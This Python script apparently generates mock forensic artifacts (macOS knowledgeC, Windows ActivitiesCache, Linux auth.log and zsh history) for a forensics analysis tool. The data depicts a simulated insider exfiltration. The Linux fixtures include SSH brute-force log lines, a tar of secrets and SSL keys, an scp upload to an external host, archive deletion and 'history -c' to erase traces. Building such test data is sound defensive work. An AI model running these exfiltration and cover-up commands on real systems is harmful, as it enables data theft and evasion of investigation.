"""Generate realistic mock forensic evidence artifacts for macOS, Windows, and Linux."""

from __future__ import annotations

import json
import sqlite3
import sys
from datetime import datetime, timedelta, timezone
from pathlib import Path

_PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(_PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(_PROJECT_ROOT))

from core.security import COREDATA_EPOCH_OFFSET

TZ_TAIPEI = timezone(timedelta(hours=8))


def _to_coredata(dt: datetime) -> float:
    return dt.astimezone(timezone.utc).timestamp() - COREDATA_EPOCH_OFFSET


def _to_unix(dt: datetime) -> int:
    return int(dt.astimezone(timezone.utc).timestamp())


def _create_mock_macos_db(db_path: Path) -> Path:
    if db_path.exists():
        db_path.unlink()

    conn = sqlite3.connect(db_path)
    try:
        conn.executescript(
            """
            CREATE TABLE ZSTRUCTUREDMETADATA (
                Z_PK INTEGER PRIMARY KEY AUTOINCREMENT,
                Z_DKSAFARIHISTORYMETADATAKEY__URL TEXT,
                Z_DKSAFARIHISTORYMETADATAKEY__TITLE TEXT,
                Z_DKAPPLICATIONACTIVITYMETADATAKEY__USERACTIVITYREQUIREDSTRING TEXT
            );

            CREATE TABLE ZOBJECT (
                Z_PK INTEGER PRIMARY KEY AUTOINCREMENT,
                ZSTREAMNAME TEXT NOT NULL,
                ZVALUESTRING TEXT,
                ZVALUEINTEGER INTEGER,
                ZSTARTDATE REAL NOT NULL,
                ZENDDATE REAL,
                ZCREATIONDATE REAL NOT NULL,
                ZSTRUCTUREDMETADATA INTEGER
            );
            """
        )

        def add_record(
            stream: str,
            start_dt: datetime,
            duration_sec: int,
            val_str: str | None = None,
            val_int: int | None = None,
            url: str | None = None,
            title: str | None = None,
            activity_detail: str | None = None,
        ) -> None:
            meta_pk = None
            if url or title or activity_detail:
                cur = conn.execute(
                    """
                    INSERT INTO ZSTRUCTUREDMETADATA (
                        Z_DKSAFARIHISTORYMETADATAKEY__URL,
                        Z_DKSAFARIHISTORYMETADATAKEY__TITLE,
                        Z_DKAPPLICATIONACTIVITYMETADATAKEY__USERACTIVITYREQUIREDSTRING
                    ) VALUES (?, ?, ?)
                    """,
                    (url, title, activity_detail),
                )
                meta_pk = cur.lastrowid

            cd_start = _to_coredata(start_dt)
            cd_end = _to_coredata(start_dt + timedelta(seconds=duration_sec))
            conn.execute(
                """
                INSERT INTO ZOBJECT (
                    ZSTREAMNAME, ZVALUESTRING, ZVALUEINTEGER,
                    ZSTARTDATE, ZENDDATE, ZCREATIONDATE, ZSTRUCTUREDMETADATA
                ) VALUES (?, ?, ?, ?, ?, ?, ?)
                """,
                (stream, val_str, val_int, cd_start, cd_end, cd_start, meta_pk),
            )

        # Normal daytime activity (2026-12-14 09:00 - 18:00 UTC+8)
        day_base = datetime(2026, 12, 14, 9, 0, 0, tzinfo=TZ_TAIPEI)
        add_record("/display/isBacklit", day_base, 1, val_int=1)
        add_record("/device/isLocked", day_base + timedelta(seconds=5), 1, val_int=0)
        add_record(
            "/app/usage",
            day_base + timedelta(minutes=2),
            5400,
            val_str="com.microsoft.VSCode",
            activity_detail="/Users/alice.lin/Projects/forensic-mind/core/models.py",
        )
        add_record(
            "/app/usage",
            day_base + timedelta(hours=1, minutes=35),
            1800,
            val_str="com.tinyspeck.slackmacgap",
        )
        add_record(
            "/app/intents",
            day_base + timedelta(hours=2, minutes=15),
            600,
            val_str="com.apple.Safari",
            url="https://intranet.corp.local/docs/Q4_Report?token=eyJhbGciOiJIUzI1NiJ9",
            title="Q4 Internal Engineering Roadmap",
        )
        add_record(
            "/app/usage",
            day_base + timedelta(hours=5),
            7200,
            val_str="com.google.Chrome",
        )
        add_record(
            "/app/usage",
            day_base + timedelta(hours=7, minutes=10),
            2400,
            val_str="com.microsoft.VSCode",
        )
        add_record("/device/isLocked", day_base + timedelta(hours=9, minutes=5), 1, val_int=1)
        add_record("/display/isBacklit", day_base + timedelta(hours=9, minutes=6), 1, val_int=0)

        # Suspicious off-hours exfiltration sequence (2026-12-15 01:45 - 02:10 UTC+8)
        night = datetime(2026, 12, 15, 1, 45, 0, tzinfo=TZ_TAIPEI)
        add_record("/display/isBacklit", night, 1, val_int=1)
        add_record("/device/isLocked", night + timedelta(seconds=12), 1, val_int=0)
        add_record(
            "/app/usage",
            night + timedelta(seconds=40),
            420,
            val_str="com.apple.Terminal",
            activity_detail="zsh - /Users/alice.lin/Documents/Secrets",
        )
        add_record(
            "/app/usage",
            night + timedelta(minutes=8),
            120,
            val_str="com.apple.finder",
            activity_detail="/Users/alice.lin/Documents/Q4_Financials.zip",
        )
        add_record(
            "/app/usage",
            night + timedelta(minutes=10, seconds=20),
            300,
            val_str="com.apple.Terminal",
        )
        add_record(
            "/app/usage",
            night + timedelta(minutes=15, seconds=35),
            180,
            val_str="ru.keepcoder.Telegram",
        )
        add_record(
            "/app/usage",
            night + timedelta(minutes=19),
            90,
            val_str="com.apple.Terminal",
        )
        add_record(
            "/app/usage",
            night + timedelta(minutes=20, seconds=45),
            150,
            val_str="ru.keepcoder.Telegram",
        )
        add_record("/device/isLocked", night + timedelta(minutes=24), 1, val_int=1)
        add_record("/display/isBacklit", night + timedelta(minutes=24, seconds=10), 1, val_int=0)

        conn.commit()
    finally:
        conn.close()

    return db_path


def _create_mock_windows_db(db_path: Path) -> Path:
    if db_path.exists():
        db_path.unlink()

    conn = sqlite3.connect(db_path)
    try:
        conn.executescript(
            """
            CREATE TABLE Activity (
                Id TEXT PRIMARY KEY,
                AppId TEXT NOT NULL,
                ActivityType INTEGER NOT NULL,
                StartTime INTEGER NOT NULL,
                EndTime INTEGER,
                LastModifiedTime INTEGER NOT NULL,
                Payload TEXT,
                ClipboardPayload TEXT
            );
            """
        )

        def add_activity(
            act_id: str,
            exe_path: str,
            start_dt: datetime,
            duration_sec: int,
            payload: dict | None = None,
            clipboard: dict | None = None,
            activity_type: int = 5,
        ) -> None:
            app_id_json = json.dumps(
                [
                    {"application": exe_path, "platform": "windows_win32"},
                    {"application": exe_path, "platform": "x_exe_path"},
                ]
            )
            start_unix = _to_unix(start_dt)
            end_unix = start_unix + duration_sec
            conn.execute(
                """
                INSERT INTO Activity (
                    Id, AppId, ActivityType, StartTime, EndTime,
                    LastModifiedTime, Payload, ClipboardPayload
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?)
                """,
                (
                    act_id,
                    app_id_json,
                    activity_type,
                    start_unix,
                    end_unix,
                    end_unix,
                    json.dumps(payload) if payload else None,
                    json.dumps(clipboard) if clipboard else None,
                ),
            )

        day_base = datetime(2026, 12, 14, 9, 15, 0, tzinfo=TZ_TAIPEI)
        add_activity(
            "win-day-1",
            r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
            day_base,
            3600,
            {"displayText": "Q4_Architecture_Spec.docx", "file": r"C:\Users\bob.chen\Documents\Q4_Architecture_Spec.docx"},
        )
        add_activity(
            "win-day-2",
            r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
            day_base + timedelta(hours=1, minutes=30),
            2400,
            {"displayText": "Corporate Portal", "contentUri": "https://portal.corp.local/dashboard?session=abc987"},
        )
        add_activity(
            "win-day-3",
            r"C:\Users\bob.chen\AppData\Local\Microsoft\Teams\current\Teams.exe",
            day_base + timedelta(hours=4),
            1800,
            {"displayText": "Daily Standup"},
        )
        add_activity(
            "win-day-4",
            r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE",
            day_base + timedelta(hours=6),
            3000,
            {"displayText": "Budget_2026.xlsx"},
        )

        # Suspicious off-hours Windows sequence (2026-12-15 01:48 - 02:08 UTC+8)
        night = datetime(2026, 12, 15, 1, 48, 0, tzinfo=TZ_TAIPEI)
        add_activity(
            "win-night-1",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            night,
            360,
            {
                "displayText": "Windows PowerShell",
                "file": r"C:\Users\bob.chen\Desktop\stage_secrets.ps1",
                "command_args": r"Compress-Archive -Path C:\Users\bob.chen\Documents\R&D_Keys -DestinationPath C:\Users\bob.chen\AppData\Local\Temp\rd_keys.zip",
            },
        )
        add_activity(
            "win-night-2",
            r"C:\Program Files\7-Zip\7zFM.exe",
            night + timedelta(minutes=6, seconds=30),
            240,
            {
                "displayText": "7-Zip File Manager",
                "file": r"C:\Users\bob.chen\AppData\Local\Temp\rd_keys.7z",
            },
        )
        add_activity(
            "win-night-3",
            r"C:\Users\bob.chen\AppData\Roaming\Telegram Desktop\Telegram.exe",
            night + timedelta(minutes=12),
            300,
            {
                "displayText": "Telegram Desktop",
                "description": "Uploaded rd_keys.7z",
            },
            clipboard={"clipboardText": r"C:\Users\bob.chen\AppData\Local\Temp\rd_keys.7z"},
        )

        conn.commit()
    finally:
        conn.close()

    return db_path


def _create_mock_linux_logs(auth_log_path: Path, zsh_history_path: Path) -> tuple[Path, Path]:
    auth_lines = [
        # Normal daytime logins & sudo
        "2026-12-14T09:10:05+08:00 prod-db-01 sshd[2101]: Accepted publickey for devops from 10.0.1.25 port 54120 ssh2",
        "2026-12-14T09:15:30+08:00 prod-db-01 sudo: devops : TTY=pts/0 ; PWD=/home/devops ; USER=root ; COMMAND=/usr/bin/systemctl status postgresql",
        "2026-12-14T14:20:11+08:00 prod-db-01 sudo: devops : TTY=pts/0 ; PWD=/home/devops/app ; USER=root ; COMMAND=/usr/bin/apt-get update",
        # Nighttime brute force -> compromise -> privilege escalation
        "2026-12-15T01:42:10+08:00 prod-db-01 sshd[8811]: Failed password for root from 185.220.101.42 port 49110 ssh2",
        "2026-12-15T01:42:18+08:00 prod-db-01 sshd[8812]: Failed password for root from 185.220.101.42 port 49114 ssh2",
        "2026-12-15T01:42:27+08:00 prod-db-01 sshd[8813]: Failed password for invalid user admin from 185.220.101.42 port 49120 ssh2",
        "2026-12-15T01:42:39+08:00 prod-db-01 sshd[8814]: Failed password for deploy from 185.220.101.42 port 49128 ssh2",
        "2026-12-15T01:42:52+08:00 prod-db-01 sshd[8815]: Failed password for deploy from 185.220.101.42 port 49135 ssh2",
        "2026-12-15T01:43:40+08:00 prod-db-01 sshd[8820]: Accepted password for deploy from 185.220.101.42 port 51922 ssh2",
        "2026-12-15T01:46:15+08:00 prod-db-01 sudo: deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/tar -czf /tmp/.cache_backup.tar.gz /home/deploy/company_secrets /etc/nginx/ssl",
        "2026-12-15T01:48:20+08:00 prod-db-01 sudo: deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/scp /tmp/.cache_backup.tar.gz exfil@185.220.101.42:/loot/",
    ]
    auth_log_path.write_text("\n".join(auth_lines) + "\n", encoding="utf-8")

    def zsh_line(dt: datetime, elapsed: int, cmd: str) -> str:
        return f": {_to_unix(dt)}:{elapsed};{cmd}"

    day_base = datetime(2026, 12, 14, 9, 12, 0, tzinfo=TZ_TAIPEI)
    night = datetime(2026, 12, 15, 1, 44, 0, tzinfo=TZ_TAIPEI)

    zsh_lines = [
        zsh_line(day_base, 1, "ls -la /home/devops/app"),
        zsh_line(day_base + timedelta(minutes=20), 3, "git status"),
        zsh_line(day_base + timedelta(hours=2), 12, "uv run pytest"),
        zsh_line(night, 1, "whoami && id"),
        zsh_line(night + timedelta(minutes=1), 2, "ls -la /home/deploy/company_secrets"),
        zsh_line(
            night + timedelta(minutes=2, seconds=15),
            18,
            "sudo tar -czf /tmp/.cache_backup.tar.gz /home/deploy/company_secrets /etc/nginx/ssl",
        ),
        zsh_line(
            night + timedelta(minutes=4, seconds=20),
            35,
            "sudo scp /tmp/.cache_backup.tar.gz exfil@185.220.101.42:/loot/",
        ),
        zsh_line(night + timedelta(minutes=6), 1, "rm -rf /tmp/.cache_backup.tar.gz"),
        zsh_line(night + timedelta(minutes=6, seconds=15), 0, "history -c"),
    ]
    zsh_history_path.write_text("\n".join(zsh_lines) + "\n", encoding="utf-8")
    return auth_log_path, zsh_history_path


def generate_all_mock_evidence(output_dir: Path | None = None) -> dict[str, Path]:
    """Generate mock macOS, Windows, and Linux forensic evidence artifacts.

    Args:
        output_dir: Directory to write generated files into. Defaults to ``sample_data/``.

    Returns:
        Mapping of artifact label to generated ``pathlib.Path``.
    """
    target_dir = Path(output_dir) if output_dir else Path(__file__).resolve().parent
    target_dir.mkdir(parents=True, exist_ok=True)

    macos_path = _create_mock_macos_db(target_dir / "mock_knowledgeC.db")
    windows_path = _create_mock_windows_db(target_dir / "mock_ActivitiesCache.db")
    auth_path, zsh_path = _create_mock_linux_logs(
        target_dir / "mock_linux_auth.log",
        target_dir / "mock_linux_zsh_history",
    )

    return {
        "macos_knowledgeC": macos_path,
        "windows_activities": windows_path,
        "linux_auth_log": auth_path,
        "linux_zsh_history": zsh_path,
    }


if __name__ == "__main__":
    generated = generate_all_mock_evidence()
    print("Generated mock forensic evidence artifacts:")
    for label, path in generated.items():
        print(f"  - {label}: {path} ({path.stat().st_size} bytes)")
